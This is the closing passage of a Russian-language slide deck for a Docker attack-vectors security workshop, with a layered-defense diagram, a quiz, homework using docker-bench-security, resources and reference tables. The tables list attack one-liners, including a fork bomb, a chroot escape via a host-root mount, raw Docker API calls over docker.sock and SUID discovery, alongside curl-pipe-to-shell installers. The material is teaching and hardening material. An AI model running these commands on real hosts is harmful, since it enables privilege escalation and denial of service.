    L1 -->|обошла| L2["🔒 закрыть сокет / proxy"]
    L2 -->|обошла| L3["🔒 userns-remap / nosuid"]
    L3 -->|обошла| L4["🔒 pids/mem/cpu лимиты"]
    L4 -->|обошла| L5["🔒 подпись + digest + rescan"]
    L5 --> X["🛑 не дошла"]
    style A fill:#F44336,color:#fff
    style X fill:#4CAF50,color:#fff
```

<v-clicks>

- 🔐 Атакующему нужно вскрыть **все** замки. Защитнику хватит, чтобы держался **хотя бы один**.
- ⚖️ Но каждый замок — риск-менеджмент, а не догма (напр. `userns-remap` ломает часть bind-mount — включаем осознанно).

</v-clicks>

<div v-click class="mt-2 text-lg">

> 💬 *«Security is a process, not a product»* — **Брюс Шнайер** (2000).

</div>

<!--
Философия дня: defense in depth. Ни один замок не идеален, но вместе они держат.
Компромиссы реальны — userns-remap, live-restore и т.п. включают, думая головой.
-->

---
layout: center
---

# 🏁 Финальный квиз

## 👉 [devops-quiz-2c930.web.app](https://devops-quiz-2c930.web.app) — **новый PIN с экрана**

<div class="text-xl mt-4 opacity-90">

Курс **«Docker Attack Vectors · Воркшоп»** → квиз **«Финальная проверка 🏁»**

</div>

<div class="text-lg mt-3 opacity-80">

15 вопросов · группа docker · сокет · SUID · fork-бомба · разведка · защита слоями

</div>

<div v-click class="mt-8 text-lg opacity-70">

Сравним с разминкой — увидим, насколько выросли за 90 минут 📈

</div>

<!--
Запускаем финальный квиз. Сравниваем средний балл с ice-breaker'ом — наглядный рост.
Спорные вопросы разбираем вживую.
-->

---

# 📝 Домашнее задание

<v-clicks>

- 🏰 Прогнать **CIS Docker Benchmark** на своём хосте:

</v-clicks>

<v-click>

```bash
docker run --rm --net host --pid host --cap-add audit_control \
  -v /var/run/docker.sock:/var/run/docker.sock -v /etc:/etc:ro \
  docker/docker-bench-security
```

</v-click>

<v-clicks>

- 🔎 Пройтись по своим `Dockerfile` / `docker-compose.yml`: где смонтирован `docker.sock`? есть ли лимиты? non-root `USER`?
- 🛠️ Доделать упражнения 1–5 из репозитория (упр. 5 — разведка — как раз для дома).
- 🤔 Вопросы: сколько `[WARN]` выдал bench? какие из 4 векторов возможны в вашей инфре? что внедрите первым?

</v-clicks>

<!--
docker-bench-security покрывает конфиг демона/хоста — слой, который мы явно не трогали.
Домашка связывает воркшоп с их реальными проектами.
-->

---
layout: center
---

# 📚 Ресурсы

<v-clicks>

- 📕 **Liz Rice — _Container Security_** (O'Reilly, 2020) — namespaces / caps / escape с нуля.
- 📘 **CIS Docker Benchmark** + `docker/docker-bench-security` — чек-лист харденинга.
- 🐇 **Snyk Labs — Leaky Vessels** (CVE-2024-21626) — разбор свежего побега из runc.
- 🔧 **Trivy**, **dive**, **cosign / Sigstore**, **docker-socket-proxy**, **Kaniko / Buildah**.
- 📜 **OWASP Docker Security Cheat Sheet** — короткий практический справочник.

</v-clicks>

<!--
Liz Rice — маст-рид. Всё проверяемо и применимо в их проектах на Практикуме.
-->

---
layout: center
class: text-center
---

# 🙏 Спасибо!

### Контейнер по умолчанию — это root. А граница живёт в ядре, не в CLI.

<div class="text-xl mt-4 opacity-85">

Четыре отмычки к одному сейфу — и замок к каждой 🔒

</div>

<div class="mt-8 text-lg opacity-70">

Вопросы? Ломаем что-нибудь ещё вместе → 🙋

</div>

<!--
Финал. Повторяем главный тезис. Открываем Q&A, при желании возвращаемся к любому
слайду с выводом по запросу зала.
-->

---
layout: section
---

# 📎 Приложение

Установка инструментов и расшифровка флагов.

---

# 🧰 Установка инструментов (Ubuntu 24.04 / WSL2)

| Инструмент | В составе? | Как поставить |
|------------|:----------:|---------------|
| `docker` | ❌ | `curl -fsSL https://get.docker.com \| sh` + `sudo usermod -aG docker $USER` ⚠️(=root!) |
| `gcc` (для SUID-демо) | ⚠️ | `sudo apt-get install -y gcc` (или собирается внутри образа) |
| `capsh` | ❌ | `sudo apt-get install -y libcap2-bin` |
| **trivy** | ❌ | `curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh \| sudo sh -s -- -b /usr/local/bin` |
| **dive** | ❌ | `docker run --rm -it -v /var/run/docker.sock:/var/run/docker.sock wagoodman/dive <image>` |
| **docker-bench** | ❌ | проще через `docker run` (см. слайд ДЗ) |

<!--
Снимает вопрос «command not found». Шутка: добавляя себя в группу docker ради удобства,
ты ставишь себе root — вспоминаем Вектор 1.
-->

---

# 🚩 Флаги `docker run`

| Флаг | Значение |
|------|----------|
| `--rm` / `-d` / `--name X` | удалить после выхода / фон / имя |
| `-it` | `-i` stdin + `-t` TTY = интерактивно |
| `-v SRC:DST` | смонтировать путь хоста внутрь |
| `--privileged` | вернуть ВСЕ capabilities + доступ к `/dev` хоста |
| `--pids-limit N` | максимум процессов (анти-fork-бомба) |
| `--memory M` / `--cpus N` | лимит RAM / долей CPU |
| `--security-opt=no-new-privileges` | запрет повышения прав через setuid (внутри контейнера) |
| `--user UID` / `--read-only` | запуск не от root / rootfs только на чтение |
| `--mount type=bind,...,nosuid`-ФС | игнорировать SUID-бит на монтировании |

<!--
Опасные (--privileged, -v /:/) произносим «красным голосом», защитные (--pids-limit,
--user, --read-only) — как чек-лист.
-->

---

# 🚩 Прочие команды воркшопа

| Команда | Что делает |
|---------|-----------|
| `chroot DIR sh` | сменить корень на `DIR` (побег через `-v /:/host`) |
| `curl --unix-socket /var/run/docker.sock http://localhost/...` | Docker API напрямую, без CLI |
| `chmod 4755` / `find / -perm -4000` | выставить SUID / найти все SUID-бинари |
| `:(){ :\|:& };:` | fork-бомба (одна строка) |
| `cat /sys/fs/cgroup/pids.max` | текущий лимит процессов cgroup |
| `docker history --no-trunc IMG` | все слои образа + команды (видны секреты!) |
| `docker save IMG \| tar -x` / `dive IMG` | достать «удалённые» файлы из слоёв |
| `trivy image --scanners secret IMG` | искать секреты в финальной ФС образа |
| `cosign verify` / `@sha256:...` | проверить подпись / пин по digest |

<!--
Полный справочник — и в RUNBOOK.md. Трюк с curl --unix-socket — главный инсайт Вектора 2.
-->
